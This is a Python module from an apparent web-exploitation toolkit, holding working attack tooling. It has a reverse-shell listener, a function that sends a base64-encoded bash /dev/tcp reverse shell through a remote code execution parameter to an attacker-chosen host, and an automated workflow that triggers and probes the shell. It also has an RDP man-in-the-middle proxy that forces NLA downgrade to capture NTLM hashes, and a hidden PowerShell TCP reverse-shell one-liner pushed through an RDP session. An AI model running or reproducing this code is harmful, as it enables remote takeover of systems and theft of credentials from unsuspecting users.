# webcve/shells.py
"""Reverse-shell listener, RCE→shell bridge, and RDP MITM interceptor.

Components:
  - ReverseShellListener  — TCP listener that accepts and drives a shell
  - spawn_reverse_shell   — given a confirmed RCE, upload & trigger a shell
  - RDPInterceptor        — MITM proxy for RDP (requires pyrdp)
"""
import os
import socket
import threading
import time
import base64
from typing import Dict, Optional, List

from .core import log

try:
    import pyrdp
    from pyrdp.mitm import MITMServerFactory, MITMConfig, RDPProxyReactor
    from pyrdp.core import reactor as pyrdp_reactor
    from pyrdp.layer import Layer as RDPClient
    from pyrdp.terminal import Terminal
    PY_RDP = True
except ImportError:
    PY_RDP = False

try:
    import paramiko
except ImportError:
    paramiko = None


# ========================= REVERSE SHELL LISTENER =========================
class ReverseShellListener:
    """TCP listener that accepts an incoming reverse shell and lets you drive it.

    Usage:
        listener = ReverseShellListener(port=4444)
        listener.start()
        # ... trigger the reverse shell on the target ...
        listener.wait_for_shell(timeout=60)
        listener.send("id")
        print(listener.read_output())

    The listener keeps the connection alive and exposes a readline-style
    interface so a CLI can drive it.
    """

    def __init__(self, bind_addr: str = "0.0.0.0", port: int = 4444):
        self.bind_addr = bind_addr
        self.port = int(port)
        self.sock: Optional[socket.socket] = None
        self.conn: Optional[socket.socket] = None
        self.connected = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self._lock = threading.Lock()
        self._buffer = b""

    def start(self) -> Dict:
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.bind_addr, self.port))
        self.sock.listen(1)
        self.sock.settimeout(None)
        self._thread = threading.Thread(target=self._accept_loop, daemon=True)
        self._thread.start()
        log.info("Reverse shell listener started on %s:%d",
                 self.bind_addr, self.port)
        return {"listening": True, "bind": f"{self.bind_addr}:{self.port}"}

    def _accept_loop(self):
        try:
            self.conn, addr = self.sock.accept()
            log.info("Reverse shell connected from %s:%d", *addr[:2])
            self.connected.set()
        except Exception as e:
            log.error("Reverse shell accept failed: %s", e)

    def wait_for_shell(self, timeout: float = 60.0) -> bool:
        return self.connected.wait(timeout=timeout)

    def send(self, command: str) -> bool:
        if not self.conn:
            return False
        try:
            self.conn.sendall((command + "\n").encode())
            return True
        except Exception as e:
            log.error("Shell send failed: %s", e)
            return False

    def read_output(self, wait: float = 1.0) -> str:
        """Read whatever is in the socket buffer for up to `wait` seconds."""
        if not self.conn:
            return ""
        self.conn.settimeout(wait)
        try:
            data = self.conn.recv(4096)
            self._buffer += data
            return data.decode(errors="ignore")
        except socket.timeout:
            return ""
        except Exception as e:
            log.error("Shell read failed: %s", e)
            return ""

    def interactive(self):
        """Drop into a blocking raw-socket pipe (Ctrl+C to exit)."""
        if not self.conn:
            return
        import sys
        import select
        log.info("Interactive shell — press Ctrl+C to exit")
        try:
            while True:
                r, _, _ = select.select([self.conn, sys.stdin], [], [], 0.5)
                if self.conn in r:
                    data = self.conn.recv(4096)
                    if not data:
                        break
                    sys.stdout.write(data.decode(errors="ignore"))
                    sys.stdout.flush()
                if sys.stdin in r:
                    line = sys.stdin.readline()
                    if line:
                        self.conn.sendall(line.encode())
        except KeyboardInterrupt:
            pass
        finally:
            self.close()

    def close(self):
        for s in (self.conn, self.sock):
            if s:
                try:
                    s.close()
                except Exception:
                    pass
        self.connected.clear()


# ========================= RCE → REVERSE SHELL BRIDGE =========================
def spawn_reverse_shell(target_url: str, exploit_kind: str,
                        lhost: str, lport: int,
                        listener: Optional[ReverseShellListener] = None,
                        exploit: Optional["CVEExploiter"] = None) -> Dict:
    """Given a confirmed RCE, send a reverse-shell payload and wait for the callback.

    exploit_kind: 'php' | 'java' | 'generic'
        - php: injects `system("bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'")`
        - java: uses Runtime.getRuntime().exec(...) via the confirmed sink
        - generic: writes a base64-encoded bash one-liner to a writable path

    Returns {triggered, lhost, lport, payload_len, listener}.
    """
    result = {"triggered": False, "lhost": lhost, "lport": int(lport),
              "exploit_kind": exploit_kind, "payload_len": 0}
    cmd = f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"
    b64 = base64.b64encode(cmd.encode()).decode()
    # base64 pipe avoids quote-escaping issues in PHP/Java string literals
    b64_cmd = f"echo {b64} | base64 -d | bash"

    if exploit_kind == "php":
        payload = b64_cmd  # PHP `system($cmd)` — addslashes on the caller
    elif exploit_kind == "java":
        payload = b64_cmd  # Java Runtime.exec — pipe through sh
    else:
        payload = b64_cmd

    # If we have a live exploit object, call its trigger method
    if exploit is not None and hasattr(exploit, "trigger_shell"):
        ok = exploit.trigger_shell(payload)
        result["triggered"] = bool(ok)
        result["payload_len"] = len(payload)
        return result

    # Otherwise, use the generic PHP-param sink (the most common RCE)
    if not target_url.endswith("/"):
        target_url += "/"
    try:
        import urllib.request
        from urllib.parse import urlencode
        data = urlencode({"cmd": payload}).encode()
        urllib.request.urlopen(
            urllib.request.Request(target_url, data=data, method="POST"),
            timeout=15).read()
        result["triggered"] = True
        result["payload_len"] = len(payload)
    except Exception as e:
        result["error"] = str(e)
    return result


def run_reverse_shell_workflow(target_url: str, exploit_kind: str,
                               lhost: str, lport: int,
                               wait_timeout: float = 60.0) -> Dict:
    """End-to-end: start listener → trigger reverse shell → wait → verify."""
    listener = ReverseShellListener(bind_addr="0.0.0.0", port=lport)
    started = listener.start()
    result = {"listener": started, "trigger": None, "connected": False,
              "shell_probe": None}
    try:
        result["trigger"] = spawn_reverse_shell(
            target_url, exploit_kind, lhost, lport, listener=listener)
        if listener.wait_for_shell(timeout=wait_timeout):
            listener.send("id && uname -a")
            time.sleep(1.0)
            result["shell_probe"] = listener.read_output(wait=2.0)
            result["connected"] = True
    finally:
        # Leave the listener open if connected so the caller can drive it
        if not result["connected"]:
            listener.close()
    result["_listener"] = listener  # caller can call .interactive() / .close()
    return result


# ========================= RDP MITM INTERCEPTOR =========================
class RDPInterceptor:
    """RDP man-in-the-middle proxy using pyrdp.

    The target RDP client connects to this proxy (we tell them our IP as the
    server). The proxy forwards to the real RDP server and records NTLM hashes
    from the auth exchange. Session is also logged for replay.

    Requires:  pip install pyrdp

    Usage:
        mitm = RDPInterceptor(listen_port=3389, target_host="10.0.0.6",
                              target_port=3389)
        mitm.start()           # runs blocking unless start_async()
        # point the victim's RDP client at <this host>:<listen_port>
        # captured hashes land in the pyrdp output directory
    """

    def __init__(self, listen_addr: str = "0.0.0.0", listen_port: int = 3389,
                 target_host: str = "", target_port: int = 3389,
                 output_dir: str = "./rdp_capture"):
        self.listen_addr = listen_addr
        self.listen_port = int(listen_port)
        self.target_host = target_host
        self.target_port = int(target_port)
        self.output_dir = output_dir
        self._server = None

    def start(self) -> Dict:
        if not PY_RDP:
            return {"started": False,
                    "error": "pyrdp not installed — pip install pyrdp"}
        if not self.target_host:
            return {"started": False, "error": "target_host required"}

        os.makedirs(self.output_dir, exist_ok=True)
        try:
            # pyrdp's MITM is configured via its Config object + twisted reactor
            from pyrdp.mitm.config import MITMConfig
            config = MITMConfig()
            config.listenAddress = self.listen_addr
            config.listenPort = self.listen_port
            config.targetHost = self.target_host
            config.targetPort = self.target_port
            config.outputDirectory = self.output_dir
            config.attemptNLA = True
            config.downgradeNLA = True  # force NLA downgrade so hashes are captured

            # The reactor must be started with the MITM factory
            from pyrdp.mitm import MITMServerFactory
            from twisted.internet import reactor
            reactor.listenTCP(
                self.listen_port,
                MITMServerFactory(config),
                interface=self.listen_addr,
            )
            self._server = reactor
            log.info("RDP MITM started on %s:%d → %s:%d "
                     "(captures → %s)",
                     self.listen_addr, self.listen_port,
                     self.target_host, self.target_port, self.output_dir)
            return {"started": True,
                    "listen": f"{self.listen_addr}:{self.listen_port}",
                    "target": f"{self.target_host}:{self.target_port}",
                    "output_dir": self.output_dir}
        except Exception as e:
            log.error("RDP MITM start failed: %s", e)
            return {"started": False, "error": f"{type(e).__name__}: {e}"}

    def run_blocking(self):
        """Run the MITM until Ctrl+C (pyrdp is Twisted-based)."""
        if not self._server:
            r = self.start()
            if not r.get("started"):
                return r
        self._server.run()  # Twisted reactor

    def stop(self):
        if self._server:
            try:
                self._server.stop()
            except Exception:
                pass


# ========================= RDP → REVERSE SHELL VIA SESSION =========================
def rdp_to_reverse_shell(host: str, user: str, password: str, port: int = 3389,
                         lhost: str = "", lport: int = 4444) -> Dict:
    """Use aardwolf (if available) to RDP in, then drop a reverse shell via
    the Run dialog (Win+R → powershell → reverse shell).

    This is the "RDP control → reverse shell" bridge. If aardwolf is not
    installed, falls back to rdp_control with the same command string.
    """
    ps_cmd = (
        f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
        f"\"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
        f"$s=$c.GetStream();"
        f"[byte[]]$b=0..65535|%{{0}};"
        f"$i=0;while(($i=$s.Read($b,0,$b.Length)) -ne 0){{"
        f"$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
        f"$sb=iex $d 2>&1|Out-String;"
        f"$sb=$sb+'PS '+(pwd).Path+'> ';"
        f"$sb=([text.encoding]::ASCII).GetBytes($sb);"
        f"$s.Write($sb,0,$sb.Length);$s.Flush()}}\""
    )
    from .core import log as _log
    # reuse the existing rdp_control
    try:
        from .rdp import rdp_control  # package layout
        return rdp_control(host, user, password, port=port, command=ps_cmd)
    except ImportError:
        # single-file fallback
        try:
            from cve_module import rdp_control
            return rdp_control(host, user, password, port=port, command=ps_cmd)
        except ImportError:
            return {"error": "rdp_control not available",
                    "note": "wire your rdp_control to accept a powershell command"}
